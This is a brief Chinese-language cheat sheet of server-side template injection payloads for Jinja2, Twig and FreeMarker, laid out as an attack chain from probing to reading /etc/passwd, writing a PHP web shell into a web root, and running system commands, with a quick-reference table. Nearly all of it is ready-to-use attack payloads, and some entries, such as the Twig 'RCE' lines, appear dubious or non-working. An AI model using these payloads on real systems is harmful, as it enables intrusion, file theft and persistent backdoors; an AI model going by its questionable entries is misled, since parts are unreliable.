# SSTI攻击链

## Jinja2 → RCE

### 1. 探测SSTI

```text
{{7*7}}
{{config}}
```

### 2. 获取配置

```text
{{config}}
{{request}}
```

### 3. 读取文件

```text
{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}
```

### 4. 写文件

```text
{{''.__class__.__mro__[2].__subclasses__()[40]('/var/www/html/shell.php','w').write('<?php system($_GET["cmd"]);?>')}}
```

### 5. 命令执行

```text
{{self.__class__.__mro__[2].__subclasses__()[40].__init__.__globals__['os'].popen('whoami').read()}}
```

---

## Twig → RCE

### 1. 探测

```text
{{7*7}}
```

### 2. 命令执行

```text
{{_self.env.getLoader().getTemplate('test').render()}}
{{_self.env.display.block_name}}
```

---

## 攻击链速查

| 模板 | 探测 | RCE |
| ------ | ------ | ----- |
| Jinja2 | `{{7*7}}` | `{{__import__('os').popen('id').read()}}` |
| Twig | `{{7*7}}` | `{{_self.env.display.block_name}}` |
| FreeMarker | `${7*7}` | `${"freemarker.template.utility.Execute"?new()("id")}` |
